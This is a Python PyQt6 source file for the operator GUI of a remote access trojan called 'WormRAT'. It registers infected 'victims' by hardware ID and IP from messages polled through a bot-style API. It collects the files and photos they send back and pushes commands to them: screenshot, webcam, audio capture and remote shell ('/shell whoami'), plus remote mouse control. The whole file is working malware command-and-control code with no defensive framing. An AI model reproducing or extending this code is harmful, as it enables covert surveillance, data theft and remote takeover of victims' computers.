from PyQt6.QtWidgets import (QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
                             QPushButton, QLabel, QTextEdit, QSplitter, QLineEdit)
from PyQt6.QtCore import Qt, QTimer
from server.victims import VictimStore, Victim
from server import api
from server.ui.victim_list import VictimList
from server.ui.control_panel import ControlPanel

class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("WormRAT — Control Panel")
        self.resize(1200, 760)
        self.store = VictimStore()
        self.offset = None
        self._build()
        self.timer = QTimer()
        self.timer.timeout.connect(self._poll)
        self.timer.start(1500)

    def _build(self):
        root = QWidget()
        self.setCentralWidget(root)
        lay = QHBoxLayout(root)
        split = QSplitter(Qt.Orientation.Horizontal)
        lay.addWidget(split)

        self.vlist = VictimList()
        self.vlist.selected.connect(self._on_select)
        split.addWidget(self.vlist)

        right = QWidget()
        rv = QVBoxLayout(right)
        self.info = QTextEdit()
        self.info.setReadOnly(True)
        rv.addWidget(QLabel("Info"))
        rv.addWidget(self.info)

        self.control = ControlPanel(self._current_chat)
        rv.addWidget(QLabel("Mouse control"))
        rv.addWidget(self.control)

        row = QHBoxLayout()
        self.cmd = QLineEdit()
        self.cmd.setPlaceholderText("команда: /screenshot, /camera, /audio, /shell whoami ...")
        self.cmd.returnPressed.connect(self._send_text)
        row.addWidget(self.cmd)
        b = QPushButton("Send")
        b.clicked.connect(self._send_text)
        row.addWidget(b)
        rv.addLayout(row)

        split.addWidget(right)

    def _poll(self):
        try:
            ups = api.poll(self.offset, timeout=1)
            for u in ups:
                self.offset = u["update_id"] + 1
                self._handle(u)
        except Exception:
            pass

    def _handle(self, u):
        msg = u.get("message") or {}
        text = msg.get("text", "")
        chat = msg.get("chat", {})
        chat_id = chat.get("id")
        if text.startswith("New victim"):
            hwid = text.split("HWID:")[1].split()[0] if "HWID:" in text else "unknown"
            ip = text.split("IP:")[1].split()[0] if "IP:" in text else "0.0.0.0"
            v = Victim(hwid, ip, chat_id or 0)
            self.store.add(v)
            self.vlist.add_victim(hwid, ip)
        elif "document" in msg or "photo" in msg:
            hwid = self.vlist.current_hwid()
            self.info.append(f"[{hwid}] file: {msg.get('caption','')}")
        elif text:
            self.info.append(f"[admin] {text}")

    def _on_select(self, hwid: str):
        v = self.store.get(hwid)
        if v:
            self.info.append(f"selected: {v.hwid} {v.ip} chat={v.chat_id}")

    def _current_chat(self):
        hwid = self.vlist.current_hwid()
        if not hwid:
            return None
        v = self.store.get(hwid)
        return v.chat_id if v else None

    def _send_text(self):
        cid = self._current_chat()
        if not cid:
            return
        text = self.cmd.text().strip()
        if text:
            api.send(cid, text)
            self.cmd.clear()
